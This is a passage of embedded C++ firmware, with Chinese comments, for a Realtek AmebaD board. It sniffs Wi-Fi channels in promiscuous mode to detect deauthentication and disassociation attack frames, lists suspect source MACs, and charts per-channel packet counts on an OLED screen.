      static unsigned long lastMgmtLog = 0;
      if (millis() - lastMgmtLog > 5000) {
        Serial.print("[Detect] Management frame: type="); Serial.print(type);
        Serial.print(" subtype="); Serial.print(subtype);
        Serial.print(" fc=0x"); Serial.println(fc, HEX);
        lastMgmtLog = millis();
      }
    }
    
    if (type != 0) continue; // 仅统计管理帧
    bool isDeauth = (subtype == 12);
    bool isDisassoc = (subtype == 10);
    if (!isDeauth && !isDisassoc) continue;
    
    const uint8_t *src = base + 10; // 地址2
    bool fromSelf = true;
    for (int i = 0; i < 6; i++) { if (src[i] != g_localMacForDetect[i]) { fromSelf = false; break; } }
    if (fromSelf) return; // 忽略本机
    
    // 记录攻击帧检测
    Serial.print("[Detect] Attack frame detected: ");
    Serial.print(isDeauth ? "Deauth" : "Disassoc");
    Serial.print(" from ");
    for (int i = 0; i < 6; i++) { Serial.print(src[i], HEX); if (i<5) Serial.print(":"); }
    Serial.println();
    
    // 设置管理帧指示器（攻击检测）
    g_showMgmtFrameIndicator = true;
    g_mgmtFrameIndicatorStartTime = millis();
    
    // 入队事件
    unsigned int nh = (g_evHead + 1) & 63;
    if (nh != g_evTail) {
      for (int i = 0; i < 6; i++) g_evBuf[g_evHead].mac[i] = src[i];
      g_evBuf[g_evHead].kind = isDeauth ? 0xC0 : 0xA0;
      g_evBuf[g_evHead].ts = millis();
      g_evHead = nh;
    }
    // 临时计数用于触发"可疑记录"
    int tIdx = -1; for (size_t j = 0; j < g_tempCounts.size(); j++) { bool eq=true; for(int k=0;k<6;k++) if (g_tempCounts[j].bssid[k]!=src[k]) {eq=false;break;} if(eq){tIdx=(int)j;break;} }
    if (tIdx == -1) { TempCount tc; memcpy(tc.bssid, src, 6); tc.d = isDeauth?1:0; tc.a = isDisassoc?1:0; g_tempCounts.push_back(tc); }
    else { if (isDeauth) g_tempCounts[tIdx].d++; if (isDisassoc) g_tempCounts[tIdx].a++; }
    // 保留最近一次用于OLED角落显示
    if (isDeauth) { g_lastDetectKind = 0xC0; } else { g_lastDetectKind = 0xA0; }
    for (int i = 0; i < 6; i++) g_lastDetectSrc[i] = src[i];
    if (len >= (unsigned)(off + 26)) { uint16_t r; memcpy(&r, base + 24, sizeof(r)); g_lastReason = r; }
    // 攻击帧命中后，在当前信道粘滞 3 秒，利于累积统计
    g_detectStickyUntilMs = millis() + 3000;
    return;
  }
}

// 数据包侦测回调函数：统计所有接收到的数据包
static void promiscPacketDetectCallback(unsigned char *buf, unsigned int len, void *userdata) {
  (void)userdata;
  if (!buf || len < 10) { // 降低最小长度要求，捕获更多数据包
    return;
  }
  
  // 增加数据包计数（统计所有可识别的数据包）
  g_packetCount++;
  g_packetDetectTotalPackets++;
  
  // 检测解除认证帧和解除关联帧（参考攻击检测功能的实现）
  if (len >= 24) {
    // 兼容多种SDK头偏移：0,4,8,24,32,36,40（实测不同固件可能前置头大小不同）
    const int tryOffsets[] = {0, 4, 8, 24, 32, 36, 40};
    for (size_t t = 0; t < sizeof(tryOffsets)/sizeof(tryOffsets[0]); t++) {
      int off = tryOffsets[t];
      if (len < (unsigned)(off + 24)) continue;
      const uint8_t *base = buf + off;
      uint16_t fc = (uint16_t)base[0] | ((uint16_t)base[1] << 8);
      uint8_t type = (fc >> 2) & 0x3;
      uint8_t subtype = (fc >> 4) & 0xF;
      
      
      // 只检测解除认证帧（subtype=12）和解除关联帧（subtype=10）
      if (type == 0) { // 管理帧
        bool isDeauth = (subtype == 12);
        bool isDisassoc = (subtype == 10);
        if (isDeauth || isDisassoc) {
          // 设置管理帧指示器
          g_showMgmtFrameIndicator = true;
          g_mgmtFrameIndicatorStartTime = millis();
          Serial.print("[PacketDetect] Attack frame detected: ");
          Serial.print(isDeauth ? "Deauth" : "Disassoc");
          Serial.print(" subtype="); Serial.println(subtype);
          break; // 找到目标帧后退出循环
        }
      }
    }
  }
}

// 启动数据包侦测
static void startPacketDetection() {
  g_packetCount = 0;
  g_packetDetectTotalPackets = 0;
  g_packetDetectRunning = true;
  g_packetDetectStartTime = millis();
  g_packetDetectLastChannelSwitch = millis();
  g_packetCountLastReset = millis();
  
  // 初始化信道列表索引
  g_currentChannelListIndex = 0;
  g_using24G = true;
  g_packetDetectChannel = channels24G[0]; // 从2.4G信道1开始
  
  // 清空历史数据
  for (int i = 0; i < 64; i++) {
    g_packetDetectHistory[i] = 0;
  }
  g_packetDetectHistoryIndex = 0;
  
  Serial.println("[PacketDetect] Starting packet detection...");
  Serial.print("[PacketDetect] Initial channel: "); Serial.println(g_packetDetectChannel);
  
  // 设置初始信道
  wext_set_channel(WLAN0_NAME, g_packetDetectChannel);
  
  // 关闭省电模式
  WiFi.disablePowerSave();
  
  #if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
  {
    // 不设置过滤器，监测所有类型的数据包
    Serial.println("[PacketDetect] No filter set - monitoring all packet types");
    
    int rcR = wifi_set_promisc_filter_reason(0); // 禁用原因码过滤
    Serial.print("[PacketDetect] wifi_set_promisc_filter_reason(0) rc="); Serial.println(rcR);
    
    int rc = wifi_set_mgnt_rxfilter(0); // 禁用管理帧过滤
    Serial.print("[PacketDetect] wifi_set_mgnt_rxfilter(0) rc="); Serial.println(rc);
  }
  #endif
  
  // 启用混杂模式
  int rc = wifi_set_promisc(RTW_PROMISC_ENABLE_2, promiscPacketDetectCallback, 1);
  Serial.print("[PacketDetect] wifi_set_promisc(RTW_PROMISC_ENABLE_2, len=1) rc="); Serial.println(rc);
  
  if (rc != 0) {
    Serial.println("[PacketDetect] RTW_PROMISC_ENABLE_2 failed, trying RTW_PROMISC_ENABLE");
    rc = wifi_set_promisc(RTW_PROMISC_ENABLE, promiscPacketDetectCallback, 1);
    Serial.print("[PacketDetect] wifi_set_promisc(RTW_PROMISC_ENABLE, len=1) rc="); Serial.println(rc);
  }
}

// 停止数据包侦测
static void stopPacketDetection() {
  Serial.println("[PacketDetect] Stopping packet detection...");
  
  // 关闭混杂模式
  #if defined(RTW_PROMISC_DISABLE)
  {
    int rc = wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
    Serial.print("[PacketDetect] wifi_set_promisc(DISABLE) rc="); Serial.println(rc);
  }
  #endif
  
  // 恢复省电模式
  #if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
  {
    int rc = wifi_set_mgnt_rxfilter(0);
    Serial.print("[PacketDetect] wifi_set_mgnt_rxfilter(0) rc="); Serial.println(rc);
  }
  #endif
  
  // 重置状态变量
  g_packetDetectRunning = false;
  g_packetDetectLastDrawMs = 0;
  g_packetDetectLastChannelSwitch = 0;
  g_packetCount = 0;
  g_packetDetectTotalPackets = 0;
  
  // 重置按键状态
  g_upKeyPressed = false;
  g_downKeyPressed = false;
  g_upKeyPressTime = 0;
  g_downKeyPressTime = 0;
  
  // 重置预览状态
  g_channelPreviewMode = false;
  g_previewChannel = 1;
  g_usingPreview24G = true;
  g_previewChannelListIndex = 0;
  g_lastPreviewSwitchTime = 0;
  g_previewSwitchPending = false;
  
  // 恢复默认字体设置以支持中文显示
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  Serial.println("[PacketDetect] Packet detection stopped and resources cleaned up");
}

// 切换到下一个信道
static void switchToNextPacketDetectChannel() {
  if (g_using24G) {
    g_currentChannelListIndex++;
    if (g_currentChannelListIndex >= channels24GCount) {
      // 切换到5G
      g_using24G = false;
      g_currentChannelListIndex = 0;
    }
  } else {
    g_currentChannelListIndex++;
    if (g_currentChannelListIndex >= channels5GCount) {
      // 循环回到2.4G
      g_using24G = true;
      g_currentChannelListIndex = 0;
    }
  }
  
  g_packetDetectChannel = g_using24G ? channels24G[g_currentChannelListIndex] : channels5G[g_currentChannelListIndex];
  
  wext_set_channel(WLAN0_NAME, g_packetDetectChannel);
  g_packetDetectLastChannelSwitch = millis();
  g_packetCount = 0; // 重置当前信道的数据包计数
  
  Serial.print("[PacketDetect] Switched to channel: "); Serial.println(g_packetDetectChannel);
}

// 切换到上一个信道
static void switchToPrevPacketDetectChannel() {
  if (g_using24G) {
    g_currentChannelListIndex--;
    if (g_currentChannelListIndex < 0) {
      // 切换到5G的最后一个信道
      g_using24G = false;
      g_currentChannelListIndex = channels5GCount - 1;
    }
  } else {
    g_currentChannelListIndex--;
    if (g_currentChannelListIndex < 0) {
      // 循环回到2.4G的最后一个信道
      g_using24G = true;
      g_currentChannelListIndex = channels24GCount - 1;
    }
  }
  
  g_packetDetectChannel = g_using24G ? channels24G[g_currentChannelListIndex] : channels5G[g_currentChannelListIndex];
  
  wext_set_channel(WLAN0_NAME, g_packetDetectChannel);
  g_packetDetectLastChannelSwitch = millis();
  g_packetCount = 0; // 重置当前信道的数据包计数
  
  Serial.print("[PacketDetect] Switched to channel: "); Serial.println(g_packetDetectChannel);
}

// 预览下一个信道（不实际切换）
static void previewNextChannel() {
  if (g_usingPreview24G) {
    g_previewChannelListIndex++;
    if (g_previewChannelListIndex >= channels24GCount) {
      // 切换到5G
      g_usingPreview24G = false;
      g_previewChannelListIndex = 0;
    }
  } else {
    g_previewChannelListIndex++;
    if (g_previewChannelListIndex >= channels5GCount) {
      // 循环回到2.4G
      g_usingPreview24G = true;
      g_previewChannelListIndex = 0;
    }
  }
  
  g_previewChannel = g_usingPreview24G ? channels24G[g_previewChannelListIndex] : channels5G[g_previewChannelListIndex];
}
// 预览上一个信道（不实际切换）
static void previewPrevChannel() {
  if (g_usingPreview24G) {
    g_previewChannelListIndex--;
    if (g_previewChannelListIndex < 0) {
      // 切换到5G的最后一个信道
      g_usingPreview24G = false;
      g_previewChannelListIndex = channels5GCount - 1;
    }
  } else {
    g_previewChannelListIndex--;
    if (g_previewChannelListIndex < 0) {
      // 循环回到2.4G的最后一个信道
      g_usingPreview24G = true;
      g_previewChannelListIndex = channels24GCount - 1;
    }
  }
  
  g_previewChannel = g_usingPreview24G ? channels24G[g_previewChannelListIndex] : channels5G[g_previewChannelListIndex];
}

// 应用预览的信道（实际切换）
static void applyPreviewChannel() {
  g_packetDetectChannel = g_previewChannel;
  g_using24G = g_usingPreview24G;
  g_currentChannelListIndex = g_previewChannelListIndex;
  
  wext_set_channel(WLAN0_NAME, g_packetDetectChannel);
  g_packetDetectLastChannelSwitch = millis();
  g_packetCount = 0; // 重置当前信道的数据包计数
  
  Serial.print("[PacketDetect] Applied preview channel: "); Serial.println(g_packetDetectChannel);
}

// 获取信道对应的频段
static String getChannelBand(int channel) {
  if (channel >= 1 && channel <= 14) {
    return "2.4G";
  } else if (channel >= 36 && channel <= 64) {
    return "5G";
  } else if (channel >= 100 && channel <= 144) {
    return "5G";
  } else if (channel >= 149 && channel <= 165) {
    return "5G";
  }
  return "Unknown";
}

// 检测按键按下和松开状态
static void updateKeyStates() {
  unsigned long currentTime = millis();
  
  // 检测UP键
  bool upKeyCurrentState = (digitalRead(KEY_UP_PIN()) == LOW);
  if (upKeyCurrentState && !g_upKeyPressed) {
    // 按键刚被按下
    g_upKeyPressed = true;
    g_upKeyPressTime = currentTime;
    // 设置上键指示器
    g_showUpIndicator = true;
    g_showDownIndicator = false; // 清除下键指示器
    // 立即切换信道（单次按键）
    switchToNextPacketDetectChannel();
  } else if (upKeyCurrentState && g_upKeyPressed) {
    // 按键持续按下，检查是否进入长按模式
    if (currentTime - g_upKeyPressTime >= 500) { // 500ms后进入长按预览模式
      if (!g_channelPreviewMode) {
        g_channelPreviewMode = true;
        // 初始化预览状态为当前状态
        g_previewChannel = g_packetDetectChannel;
        g_usingPreview24G = g_using24G;
        g_previewChannelListIndex = g_currentChannelListIndex;
        g_lastPreviewSwitchTime = currentTime;
      } else if (currentTime - g_lastPreviewSwitchTime >= 300) { // 每300ms切换一次预览
        if (!g_previewSwitchPending) {
          g_previewSwitchPending = true;
          previewNextChannel();
          g_lastPreviewSwitchTime = currentTime;
        } else if (currentTime - g_lastPreviewSwitchTime >= 50) {
          // 50ms后重置标志，允许下次切换
          g_previewSwitchPending = false;
        }
      }
    }
  } else if (!upKeyCurrentState && g_upKeyPressed) {
    // 按键刚被松开
    g_upKeyPressed = false;
    g_previewSwitchPending = false; // 重置切换标志
    // 如果不是长按模式，隐藏指示器
    if (!g_channelPreviewMode) {
      g_showUpIndicator = false;
    }
    if (g_channelPreviewMode) {
      // 应用预览的信道
      applyPreviewChannel();
      g_channelPreviewMode = false;
      g_showUpIndicator = false; // 长按结束后也隐藏指示器
    }
  }
  
  // 检测DOWN键
  bool downKeyCurrentState = (digitalRead(KEY_DOWN_PIN()) == LOW);
  if (downKeyCurrentState && !g_downKeyPressed) {
    // 按键刚被按下
    g_downKeyPressed = true;
    g_downKeyPressTime = currentTime;
    // 设置下键指示器
    g_showDownIndicator = true;
    g_showUpIndicator = false; // 清除上键指示器
    // 立即切换信道（单次按键）
    switchToPrevPacketDetectChannel();
  } else if (downKeyCurrentState && g_downKeyPressed) {
    // 按键持续按下，检查是否进入长按模式
    if (currentTime - g_downKeyPressTime >= 500) { // 500ms后进入长按预览模式
      if (!g_channelPreviewMode) {
        g_channelPreviewMode = true;
        // 初始化预览状态为当前状态
        g_previewChannel = g_packetDetectChannel;
        g_usingPreview24G = g_using24G;
        g_previewChannelListIndex = g_currentChannelListIndex;
        g_lastPreviewSwitchTime = currentTime;
      } else if (currentTime - g_lastPreviewSwitchTime >= 300) { // 每300ms切换一次预览
        if (!g_previewSwitchPending) {
          g_previewSwitchPending = true;
          previewPrevChannel();
          g_lastPreviewSwitchTime = currentTime;
        } else if (currentTime - g_lastPreviewSwitchTime >= 50) {
          // 50ms后重置标志，允许下次切换
          g_previewSwitchPending = false;
        }
      }
    }
  } else if (!downKeyCurrentState && g_downKeyPressed) {
    // 按键刚被松开
    g_downKeyPressed = false;
    g_previewSwitchPending = false; // 重置切换标志
    // 如果不是长按模式，隐藏指示器
    if (!g_channelPreviewMode) {
      g_showDownIndicator = false;
    }
    if (g_channelPreviewMode) {
      // 应用预览的信道
      applyPreviewChannel();
      g_channelPreviewMode = false;
      g_showDownIndicator = false; // 长按结束后也隐藏指示器
    }
  }
}

/**
 * @brief Draw a dashed line on the OLED display.
 * @param x1 Start x
 * @param y1 Start y
 * @param x2 End x
 * @param y2 End y
 * @param dashLength Length of each dash in pixels (default 2)
 */
static void drawDashedLine(int x1, int y1, int x2, int y2, int dashLength = 2) {
  int dx = abs(x2 - x1);
  int dy = abs(y2 - y1);
  int steps = (dx > dy) ? dx : dy;
  
  for (int i = 0; i < steps; i += dashLength * 2) {
    int x = x1 + (x2 - x1) * i / steps;
    int y = y1 + (y2 - y1) * i / steps;
    int nextI = i + dashLength;
    if (nextI > steps) nextI = steps;
    int endX = x1 + (x2 - x1) * nextI / steps;
    int endY = y1 + (y2 - y1) * nextI / steps;
    display.drawLine(x, y, endX, endY, SSD1306_WHITE);
  }
}

/**
 * @brief Render packet history chart and average line on OLED.
 */
static void drawPacketChart() {
  // 图表区域：x=0-127, y=20-60 (高度40像素，增加高度以填补删除packets统计后的空间)
  int chartX = 0;
  int chartY = 20;
  int chartWidth = 128;
  int chartHeight = 40;
  
  // 绘制图表边框
  display.drawRect(chartX, chartY, chartWidth, chartHeight, SSD1306_WHITE);
  
  // 找到历史数据中的最大值用于缩放
  unsigned long maxPackets = 1;
  unsigned long totalPackets = 0;
  int validDataCount = 0;
  for (int i = 0; i < 64; i++) {
    if (g_packetDetectHistory[i] > maxPackets) {
      maxPackets = g_packetDetectHistory[i];
    }
    if (g_packetDetectHistory[i] > 0) {
      totalPackets += g_packetDetectHistory[i];
      validDataCount++;
    }
  }
  
  // 计算平均数
  unsigned long averagePackets = validDataCount > 0 ? totalPackets / validDataCount : 0;
  
  // 绘制数据点（最多显示64个点，每个点宽度2像素）
  int pointWidth = 2;
  int maxPoints = chartWidth / pointWidth;
  int startIndex = (g_packetDetectHistoryIndex - maxPoints + 64) % 64;
  
  for (int i = 0; i < maxPoints; i++) {
    int dataIndex = (startIndex + i) % 64;
    unsigned long packetCount = g_packetDetectHistory[dataIndex];
    
    if (packetCount > 0) {
      // 计算柱状图高度
      int barHeight = (int)((float)packetCount / (float)maxPackets * (chartHeight - 2));
      if (barHeight < 1) barHeight = 1;
      if (barHeight > chartHeight - 2) barHeight = chartHeight - 2;
      
      // 绘制柱状图
      int x = chartX + 1 + i * pointWidth;
      int y = chartY + chartHeight - 1 - barHeight;
      display.fillRect(x, y, pointWidth - 1, barHeight, SSD1306_WHITE);
    }
  }
  
  // 绘制平均数线（虚线）
  if (averagePackets > 0 && maxPackets > 0) {
    int averageHeight = (int)((float)averagePackets / (float)maxPackets * (chartHeight - 2));
    if (averageHeight > 0 && averageHeight < chartHeight - 2) {
      int averageY = chartY + chartHeight - 1 - averageHeight;
      drawDashedLine(chartX + 1, averageY, chartX + chartWidth - 1, averageY, 3);
    }
  }
}

/**
 * @brief Initialize attack detection in promiscuous mode and set filters.
 *
 * Resets counters, sets initial channel/group, configures AmebaD promisc
 * filters and callbacks for deauth/disassoc detection.
 */
static void startAttackDetection() {
  g_detectDeauthCount = 0;
  g_detectDisassocCount = 0;
  g_attackDetectRunning = true;
  WiFi.macAddress(g_localMacForDetect);
  Serial.println("[Detect] Starting attack detection...");
  Serial.print("[Detect] Local MAC: ");
  for (int i = 0; i < 6; i++) { Serial.print(g_localMacForDetect[i], HEX); if (i<5) Serial.print(":"); }
  Serial.println();
  // 关闭省电并设置过滤器（AmebaD）
  WiFi.disablePowerSave();
  
  // 先设置信道，再启用混杂模式
  int total = 0;
  const uint8_t* channels = getCurrentChannelGroup(total);
  if (total > 0) {
    wext_set_channel(WLAN0_NAME, channels[0]);
    Serial.print("[Detect] Set initial channel: "); Serial.println(channels[0]);
    Serial.print("[Detect] Channel group: "); Serial.println(getCurrentChannelGroupName());
  }
  
  #if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
    {
      // 尝试更宽松的过滤器配置
      promisc_filter_t pf; pf.filter_mode = PROMISC_FILTER_MASK_MGMT;
      int rcF = wifi_set_promisc_filter(&pf);
      Serial.print("[Detect] wifi_set_promisc_filter(MGMT) rc="); Serial.println(rcF);
      
      // 如果过滤器设置失败，尝试不设置过滤器
      if (rcF != 0) {
        Serial.println("[Detect] Filter setup failed, trying without filter");
      }
      
      int rcR = wifi_set_promisc_filter_reason(1);
      Serial.print("[Detect] wifi_set_promisc_filter_reason(1) rc="); Serial.println(rcR);
      
      int rc = wifi_set_mgnt_rxfilter(1);
      Serial.print("[Detect] wifi_set_mgnt_rxfilter(1) rc="); Serial.println(rc);
    }
  #endif
  
  // 尝试使用更高级别的混杂模式
  int rc = wifi_set_promisc(RTW_PROMISC_ENABLE_2, promiscDetectCallback, 1);
  Serial.print("[Detect] wifi_set_promisc(RTW_PROMISC_ENABLE_2, len=1) rc="); Serial.println(rc);
  
  // 如果高级别失败，回退到标准级别
  if (rc != 0) {
    Serial.println("[Detect] RTW_PROMISC_ENABLE_2 failed, trying RTW_PROMISC_ENABLE");
    rc = wifi_set_promisc(RTW_PROMISC_ENABLE, promiscDetectCallback, 1);
    Serial.print("[Detect] wifi_set_promisc(RTW_PROMISC_ENABLE, len=1) rc="); Serial.println(rc);
  }
  
  g_attackDetectLastChSwitchMs = millis();
  g_attackDetectLastDrawMs = 0;
  g_attackDetectChIndex = 0;

  // 启用后直接开始检测，无回退尝试
}

static void stopAttackDetection() {
  Serial.println("[Detect] Stopping attack detection...");
  
  // 关闭混杂模式
  #if defined(RTW_PROMISC_DISABLE)
    {
      int rc = wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
      Serial.print("[Detect] wifi_set_promisc(DISABLE) rc="); Serial.println(rc);
    }
  #endif
  
  // 清理过滤器设置
  #if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
    {
      promisc_filter_t pf; pf.filter_mode = 0;
      wifi_set_promisc_filter(&pf);
      wifi_set_promisc_filter_reason(0);
      wifi_set_mgnt_rxfilter(0);
    }
  #endif
  
  // 重置所有状态变量
  g_attackDetectRunning = false;
  g_attackDetectLastDrawMs = 0;
  g_attackDetectLastChSwitchMs = 0;
  g_attackDetectChIndex = 0;
  g_detectStickyUntilMs = 0;
  g_lastDetectLogMs = 0;
  
  // 重置信道组到默认状态
  g_currentChannelGroup = CHANNEL_GROUP_24G_5G_COMMON;
  
  Serial.println("[Detect] Attack detection stopped and resources cleaned up");
}

// 简易OLED页面：显示统计并自动换信道
void drawAttackDetectPage() {
  // 初始化UI与统计
  g_detectUiMode = 0;
  g_recordsPage = 0;
  g_totalDeauth = 0;
  g_totalDisassoc = 0;
  g_suspects.clear();
  g_tempCounts.clear();
  g_promiscCbHits = 0;
  g_mgmtFramesSeen = 0;
  for (int i = 0; i < 16; i++) {
    g_subtypeHistogram[i] = 0;
  }
  g_evHead = 0;
  g_evTail = 0;
  g_lastDetectKind = 0;
  g_lastReason = 0;
  detect_border_always_on = false;
  detect_flash_remaining_toggles = 0;
  
  // 确保信道组设置正确
  g_currentChannelGroup = CHANNEL_GROUP_24G_5G_COMMON;
  g_attackDetectChIndex = 0;
  
  startAttackDetection();
  
  const unsigned long drawInterval = 200;
  const unsigned long baseDwellMs = 1000; // 基础驻留1s
  unsigned long dwellStartMs = millis();
  bool seenInDwell = false;
  bool initialPromptShown = false; // 标记是否已显示初始提示
  
  while (true) {
    // 在第一次绘制完成后显示初始提示弹窗
    if (!initialPromptShown && g_attackDetectLastDrawMs > 0) {
      showModalMessage("按下UP键", "切换监听信道组");
      initialPromptShown = true;
    }
    unsigned long now = millis();
    // 处理事件队列：更新总计与可疑列表
    while (g_evTail != g_evHead) {
      DetectEvent ev = g_evBuf[g_evTail];
      g_evTail = (g_evTail + 1) & 63;
      if (ev.kind == 0xC0) g_totalDeauth++; else if (ev.kind == 0xA0) g_totalDisassoc++;
      seenInDwell = true;
      // 临时计数中累计
      int tIdx = -1; for (size_t j=0;j<g_tempCounts.size();j++){ bool eq=true; for(int k=0;k<6;k++) if (g_tempCounts[j].bssid[k]!=ev.mac[k]) {eq=false;break;} if(eq){tIdx=(int)j;break;} }
      if (tIdx==-1){ TempCount tc; memcpy(tc.bssid, ev.mac, 6); tc.d = (ev.kind==0xC0)?1:0; tc.a = (ev.kind==0xA0)?1:0; g_tempCounts.push_back(tc);} 
      else { if (ev.kind==0xC0) g_tempCounts[tIdx].d++; else g_tempCounts[tIdx].a++; }
      // 若该BSSID在本驻留内累计>=5，则加入/更新可疑记录
      int cntIdx = (tIdx==-1) ? (int)g_tempCounts.size()-1 : tIdx;
      unsigned int sum = g_tempCounts[cntIdx].d + g_tempCounts[cntIdx].a;
      if (sum >= 5) {
        int sIdx = -1; for (size_t i=0;i<g_suspects.size();i++){ bool eq=true; for(int k=0;k<6;k++) if (g_suspects[i].bssid[k]!=ev.mac[k]) {eq=false;break;} if(eq){sIdx=(int)i;break;} }
        if (sIdx==-1){ 
          SuspectRecord rec; memcpy(rec.bssid, ev.mac, 6); rec.deauthCount = g_tempCounts[cntIdx].d; rec.disassocCount = g_tempCounts[cntIdx].a; rec.lastSeenMs = ev.ts; g_suspects.push_back(rec);
          // 新记录添加时触发边框闪烁
          if (!detect_border_always_on) {
            detect_border_always_on = true;
          }
          detect_flash_remaining_toggles = 4; // 闪烁两下
          detect_border_flash_visible = true;
        } 
        else { 
          g_suspects[sIdx].deauthCount += (ev.kind==0xC0); g_suspects[sIdx].disassocCount += (ev.kind==0xA0); g_suspects[sIdx].lastSeenMs = ev.ts; 
          // 更新现有记录时不触发边框闪烁，只在添加新记录时闪烁
        }
      }
    }

    // 信道轮换逻辑：基础1.5s，无数据则切换；检测到数据则延长到3.0s
    unsigned long dwellElapsed = now - dwellStartMs;
    unsigned long dwellLimit = seenInDwell ? (baseDwellMs * 2) : baseDwellMs;
    if (dwellElapsed >= dwellLimit) {
      int total = 0;
      const uint8_t* channels = getCurrentChannelGroup(total);
      if (total > 0) {
        g_attackDetectChIndex = (g_attackDetectChIndex + 1) % total;
        int ch = channels[g_attackDetectChIndex];
        wext_set_channel(WLAN0_NAME, ch);
        Serial.print("[Detect] Switch channel -> "); Serial.println(ch);
        dwellStartMs = now; seenInDwell = false; g_tempCounts.clear();
      }
    }

    if (now - g_attackDetectLastDrawMs >= drawInterval) {
      g_attackDetectLastDrawMs = now;
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);

      int total = 0;
      const uint8_t* channels = getCurrentChannelGroup(total);
      int curCh = (total > 0 ? channels[g_attackDetectChIndex] : 0);

      if (g_detectUiMode == 0) {
        // 主页（对齐 drawWebTestMain 的四行排版：y=12,28,44,60）
        const char* t1 = "[攻击帧检测中]"; int w1 = u8g2_for_adafruit_gfx.getUTF8Width(t1); int x1 = (display.width()-w1)/2; if (x1<0) x1=0;
        u8g2_for_adafruit_gfx.setCursor(x1, 12); u8g2_for_adafruit_gfx.print(t1);
        String t2 = String("监听信道：") + String(curCh) + "/" + getCurrentChannelGroupShortName(); int w2 = u8g2_for_adafruit_gfx.getUTF8Width(t2.c_str()); int x2=(display.width()-w2)/2; if(x2<0)x2=0;
        u8g2_for_adafruit_gfx.setCursor(x2, 28); u8g2_for_adafruit_gfx.print(t2);
        const char* t3 = "查看可疑记录"; int w3 = u8g2_for_adafruit_gfx.getUTF8Width(t3); 
        // 计算文字+箭头的总宽度，然后整体居中
        int arrowWidth = 0; // 箭头宽度
        int spacing = 5; // 文字和箭头之间的间距
        int totalWidth = w3 + spacing + arrowWidth;
        int x3 = (display.width() - totalWidth) / 2; if(x3<0) x3=0;
        u8g2_for_adafruit_gfx.setCursor(x3, 44); u8g2_for_adafruit_gfx.print(t3);
        // 右箭头（与文字垂直居中对齐，位置相对于文字右边缘）
        int arrowY = 44 - 8; // 文字基线y=44，箭头中心应该在文字中心，文字高度约10px，向上移动4像素
        int arrowX = x3 + w3 + spacing; // 箭头左边缘位置
        display.fillTriangle(arrowX, arrowY, arrowX, arrowY+6, arrowX+6, arrowY+3, SSD1306_WHITE);
        
        // 绘制"查看可疑记录"圆角边框：
        // 规则：
        // - 有记录后常亮
        // - 只在添加新的SSID/MAC地址记录时，边框闪烁两下（4次可见性翻转）
        {
          bool should_draw_border = false;
          if (detect_border_always_on && !g_suspects.empty()) {
            should_draw_border = true;
          }
          if (detect_flash_remaining_toggles > 0) {
            unsigned long now_ms = millis();
            // 每150ms切换一次可见性
            if (now_ms - detect_last_flash_toggle_ms >= 150UL) {
              detect_last_flash_toggle_ms = now_ms;
              detect_border_flash_visible = !detect_border_flash_visible;
              detect_flash_remaining_toggles--;
            }
            // 闪烁阶段以当前可见性为准（可覆盖常亮，实现闪烁效果）
            should_draw_border = detect_border_flash_visible;
          }
          if (should_draw_border) {
            int text_y_baseline = 44;
            int text_height = 10; // 估算高度
            int pad_x = 2;
            int pad_y = 2;
            int rect_x = x3 - pad_x - 1;
            int rect_y = text_y_baseline - text_height - pad_y;
            int rect_w = w3 + pad_x * 2 + 2;
            int rect_h = text_height + pad_y * 2;
            int r = 3; // 圆角半径
            display.drawRoundRect(rect_x, rect_y, rect_w, rect_h, r, SSD1306_WHITE);
          }
        }
        const char* t4 = "↓ 监听统计 ↓"; int w4 = u8g2_for_adafruit_gfx.getUTF8Width(t4); int x4=(display.width()-w4)/2; if(x4<0)x4=0;
        u8g2_for_adafruit_gfx.setCursor(x4, 60); u8g2_for_adafruit_gfx.print(t4);
        

      } else if (g_detectUiMode == 1) {
        // 记录列表（与参考样式一致的基线：标题y=12，主体y=28/44/60）
        u8g2_for_adafruit_gfx.setCursor(2, 12); u8g2_for_adafruit_gfx.print("《 返回");
        int pages = (int)g_suspects.size(); if (pages==0) pages=1;
        String mid = String(g_recordsPage + 1) + "/" + String(pages);
        int wm = u8g2_for_adafruit_gfx.getUTF8Width(mid.c_str()); int xm=(display.width()-wm)/2; if(xm<0)xm=0;
        u8g2_for_adafruit_gfx.setCursor(xm, 12); u8g2_for_adafruit_gfx.print(mid);
        int wr = u8g2_for_adafruit_gfx.getUTF8Width("翻页 》"); u8g2_for_adafruit_gfx.setCursor(display.width()-wr-2, 12); u8g2_for_adafruit_gfx.print("翻页 》");
        if (!g_suspects.empty()) {
          int idx = g_recordsPage % (int)g_suspects.size();
          // SSID 或 MAC 居中 y=28（过长滚动）
          char macBuf[20]; snprintf(macBuf, sizeof(macBuf), "%02X:%02X:%02X:%02X:%02X:%02X",
            g_suspects[idx].bssid[0], g_suspects[idx].bssid[1], g_suspects[idx].bssid[2], g_suspects[idx].bssid[3], g_suspects[idx].bssid[4], g_suspects[idx].bssid[5]);
          String label = String(macBuf);
          for (size_t i=0;i<scan_results.size();i++){ bool eq=true; for(int k=0;k<6;k++) if (scan_results[i].bssid[k]!=g_suspects[idx].bssid[k]) {eq=false;break;} if(eq){ label=scan_results[i].ssid; break; } }
          static int scrollX = 0; static unsigned long lastScrollMs = 0; const int scrollDelay = 120; // ms
          int textW = u8g2_for_adafruit_gfx.getUTF8Width(label.c_str());
          if (textW <= display.width()-2) {
            int xl=(display.width()-textW)/2; if(xl<0) xl=0; u8g2_for_adafruit_gfx.setCursor(xl, 28); u8g2_for_adafruit_gfx.print(label);
            scrollX = 0; // 重置滚动
          } else {
            if (millis() - lastScrollMs > (unsigned)scrollDelay) { scrollX = (scrollX + 2) % (textW + 16); lastScrollMs = millis(); }
            // 绘制一个窗口视图
            int startX = scrollX;
            // 简单实现：截断在可视宽度内分段打印（UTF8下精确裁剪较复杂，这里以像素滚动代替）
            // 将文本整体左移 startX 像素
